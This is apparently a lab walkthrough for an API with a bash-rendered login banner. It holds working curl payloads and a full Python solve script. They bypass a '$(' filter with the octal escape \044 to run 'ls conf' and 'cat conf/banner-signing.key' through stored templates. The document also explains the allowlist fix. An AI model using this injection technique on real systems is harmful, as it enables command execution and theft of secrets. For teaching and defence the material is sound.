# Walkthrough — Automation API: a login banner that bash expands

**Accounts:** `marcus.chen` (Operator) and `dana.whitfield` (Administrator) · **API:** REST,
`http://127.0.0.1:8480/api/v2` · **Worker:** `banner-api-01` (Debian, `bash scripts/render-banner.sh` started with
an argument list)

The chain: **preview** a banner (documented REST) → **follow** its `Link` header to the template (undocumented
REST) → **borrow** the administrator's key (normal pages) → **store** a template the filter does not recognise
(REST `PUT`) → **preview** again and read the result. Two techniques meet: environment-specific behaviour (bash
prompt expansion) and second-order injection (stored now, expanded by every later preview).

## 1. Get a key and preview a banner

1. Sign in to NexaOps as `marcus.chen`, open **My account → API access** and copy the key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # marcus.chen's key
   export NX=http://127.0.0.1:8480
   ```

2. The OpenAPI document has one banner operation, `GET /v2/fleet/hosts/{host}/banner`. Preview the banner of
   `app-01`, with the response headers:

   ```bash
   curl -s -i -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/fleet/hosts/app-01/banner
   ```

   ```http
   HTTP/1.1 200 OK
   Content-Type: application/json
   Link: </api/v2/fleet/banners/FRA1>; rel="template"

   {"banner": "NexaOps managed host app-01 (app-01.nexaops.internal)\nFrankfurt Data Center - authorised use only\nBanner checked Wed Dec 03 10:14:52", ...}
   ```

## 2. The way in: the Link header

3. `rel="template"` names a route the reference does not list. Follow it:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/fleet/banners/FRA1
   ```

   ```json
   {"editableBy": "Administrator", "site": "FRA1",
    "template": "NexaOps managed host \\h (\\H)\\nFrankfurt Data Center - authorised use only\\nBanner checked \\d \\t",
    "updatedAt": "2026-11-20T09:12:00Z", "updatedBy": "dana.whitfield"}
   ```

   `\h`, `\H`, `\d`, `\t`, `\n`: these are the escapes of a **bash prompt** (`PS1`). The preview prints the date the
   way bash's `\d` does (`Wed Dec 03`) — the renderer is bash's own prompt expansion.

4. `PUT` the same template back as the operator:

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"template": "test"}' $NX/api/v2/fleet/banners/FRA1
   ```

   `403`: `Login banner templates are edited by administrators.`

## 3. The administrator's key

5. The lab's accounts include the administrator `dana.whitfield`. Sign in to NexaOps as her (a private window, or
   sign out first), open **My account → API access** and copy her key:

   ```bash
   export ADMIN_KEY=nxo_live_...              # dana.whitfield's key
   ```

   With it, `PUT` works: `-d '{"template": "\\h: maintenance tonight 22:00"}'` changes the FRA1 banner.

## 4. Get past the template filter

6. Command syntax is refused:

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $ADMIN_KEY" -H 'Content-Type: application/json' \
     -d '{"template": "$(id)"}' $NX/api/v2/fleet/banners/FRA1
   ```

   `400`: `` A banner template may not contain $( ` ; | & < > or line breaks (use \n). ``

7. bash expands a prompt in two passes: first it **decodes** the backslash escapes (`\h`, `\t`, … and `\nnn`, a
   character by its octal code), then it **expands** the result — parameter expansion, command substitution,
   arithmetic — because `promptvars` is on by default. The filter looks at the text before the first pass. `$` is
   octal `044`, so `\044(ls conf)` holds no `$(` but becomes `$(ls conf)` before bash expands it:

   ```bash
   curl -s -X PUT -H "Authorization: Bearer $ADMIN_KEY" -H 'Content-Type: application/json' \
     -d '{"template": "\\044(ls conf)"}' $NX/api/v2/fleet/banners/FRA1
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/fleet/hosts/app-01/banner
   ```

   The banner is `banner-signing.key banners.conf`.

## 5. Read the key

8. ```bash
   curl -s -X PUT -H "Authorization: Bearer $ADMIN_KEY" -H 'Content-Type: application/json' \
     -d '{"template": "\\044(cat conf/banner-signing.key)"}' $NX/api/v2/fleet/banners/FRA1
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/fleet/hosts/app-01/banner
   ```

   The banner is the signing key, `lbk-` and 24 hex digits. Put the original template back afterwards (the
   solution script does).

The template request as raw HTTP:

```http
PUT /api/v2/fleet/banners/FRA1 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"template": "\\044(cat conf/banner-signing.key)"}
```

## Why it only works here

The renderer is a bash script that receives the site, host and FQDN as arguments — no command line is built from
request data — and prints `"${template@P}"`. `@P` is bash's prompt expansion (the one `PS1`, `PS2` and `PS4` go
through). In dash or any POSIX `sh` the same text is only text: `printf '%s\n' '\044(whoami)'` prints
`\044(whoami)`. This is a property of the shell that renders the template, not of how the program was started.

## How completion is detected

The worker checks every banner preview it renders: the lab is solved when a preview contains the current
signing key (rotated on every reset) while the worker runs its vulnerable implementation.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Previews still render, and an administrator can still store `\h: maintenance tonight 22:00`.
3. `\044(ls conf)` gets `400`: `` A banner template is printable text without $, ", ` or backslashes other than the
   escapes \h \H \d \t \n. `` A template stored before the switch is shown as plain text, never expanded.

## Why the fix works

```python
values = {"h": host, "H": fqdn, "d": now.strftime("%a %b %d"), "t": now.strftime("%H:%M:%S"), "n": "\n"}
text = re.sub(r"\\([hHdtn])", lambda m: values[m.group(1)], template)   # five escapes, the rest is text
```

The application decides what each escape means and nothing else is interpreted, so there is no second pass for
an encoded character to survive into. Checking the template after decoding — against an allowlist of what a
banner needs — closes the store side as well.

## Solution script

`labs/rest-login-banner-prompt-chain/solve.py` runs the whole chain (Python 3, standard library only):

```bash
python3 labs/rest-login-banner-prompt-chain/solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 44 solution: a login banner that bash expands.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and as the administrator dana.whitfield and copies both API keys from My account, follows
the banner preview's Link header to the site's template, stores a template whose \\044 escape bash's prompt
expansion turns into "$", and reads the banner signing key from the next preview. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
HOST = "app-01"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, payload: dict | None = None):
    body = json.dumps(payload).encode() if payload is not None else None
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if body is not None:
        request.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, json.loads(exc.read() or b"{}")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    operator = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The documented preview, and the way in: its Link header names the site's template.
    preview_url = f"{base}/api/v2/fleet/hosts/{HOST}/banner"
    status, headers, preview = call("GET", preview_url, operator)
    if status != 200:
        fail(f"preview failed: {status}")
    link = re.search(r'<([^>]+)>;\s*rel="template"', headers.get("Link") or "")
    if not link:
        fail("no template link on the preview")
    template_url = base + link.group(1)
    print(f"[+] {HOST} shows {preview['lines'][0]!r}; template: {link.group(1)}")

    # 2. The template is written with PS1 escapes, and only administrators may change it.
    status, _, template = call("GET", template_url, operator)
    original = template["template"]
    print(f"[+] template {original!r}, editable by {template['editableBy']}")
    status, _, refused = call("PUT", template_url, operator, {"template": original})
    print(f"[+] as the operator: {status} {refused.get('error', {}).get('message')}")

    # 3. The administrator's key, from the administrator's own My account page.
    admin = api_key(base, "dana.whitfield")
    print("[+] API key of dana.whitfield copied from My account")

    def banner_with(template_text: str) -> list[str]:
        # 4. Store the template as the administrator, 5. preview it.
        status, _, stored = call("PUT", template_url, admin, {"template": template_text})
        if status != 200:
            fail(f"template refused ({status}): {stored.get('error', {}).get('message')}")
        status, _, shown = call("GET", preview_url, operator)
        if status != 200:
            fail(f"preview failed: {status}")
        return shown["lines"]

    # "$(" is refused, but prompt expansion decodes the octal escape \044 into "$" before it expands.
    listing = " ".join(banner_with(r"\044(ls conf)"))
    print(f"[+] conf holds: {listing}")
    key_file = next((name for name in listing.split() if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    lines = banner_with(rf"\044(cat conf/{key_file})")
    secret = next((m.group(0) for line in lines for m in [re.search(r"lbk-[0-9a-f]{24}", line)] if m), None)
    call("PUT", template_url, admin, {"template": original})      # leave the site's banner as it was
    if secret is None:
        fail(f"no key in the banner: {lines}")
    print(f"[+] banner signing key: {secret}")


if __name__ == "__main__":
    main()
```
